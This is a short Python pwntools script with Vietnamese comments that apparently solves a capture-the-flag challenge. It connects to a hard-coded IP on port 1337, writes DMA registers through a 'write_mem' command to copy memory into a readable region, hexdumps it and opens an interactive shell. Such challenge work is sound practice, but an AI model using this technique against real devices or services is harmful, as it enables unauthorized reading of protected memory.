from pwn import *

def main():
    host = '51.11.228.103'
    port = 1337

    # Tắt bớt log của pwntools cho gọn màn hình
    context.log_level = 'info'

    log.info(f"Đang kết nối đến {host}:{port}...")
    io = remote(host, port)

    log.info("Đã vào shell! Đang gửi payload DMA...")

    # Dùng sendlineafter để chờ đúng prompt mới gửi lệnh, tránh trôi buffer
    io.sendlineafter(b'user@socos:~$ ', b'write_mem 0x4018 0x000200')
    io.sendlineafter(b'user@socos:~$ ', b'write_mem 0x4020 0x002000')
    io.sendlineafter(b'user@socos:~$ ', b'write_mem 0x4028 0x000040')
    
    log.info("DMA transfer hoàn tất. Đang hexdump...")
    io.sendlineafter(b'user@socos:~$ ', b'hexdump 0x2000 0x40')
    
    # Nhận toàn bộ output trả về trong 1 giây để đảm bảo không bị sót chữ nào
    print(io.recv(timeout=1).decode())
    print("="*50 + "\n")

    # Giữ lại shell tương tác đề phòng trường hợp bạn muốn vọc thêm
    io.interactive()

if __name__ == '__main__':
    main()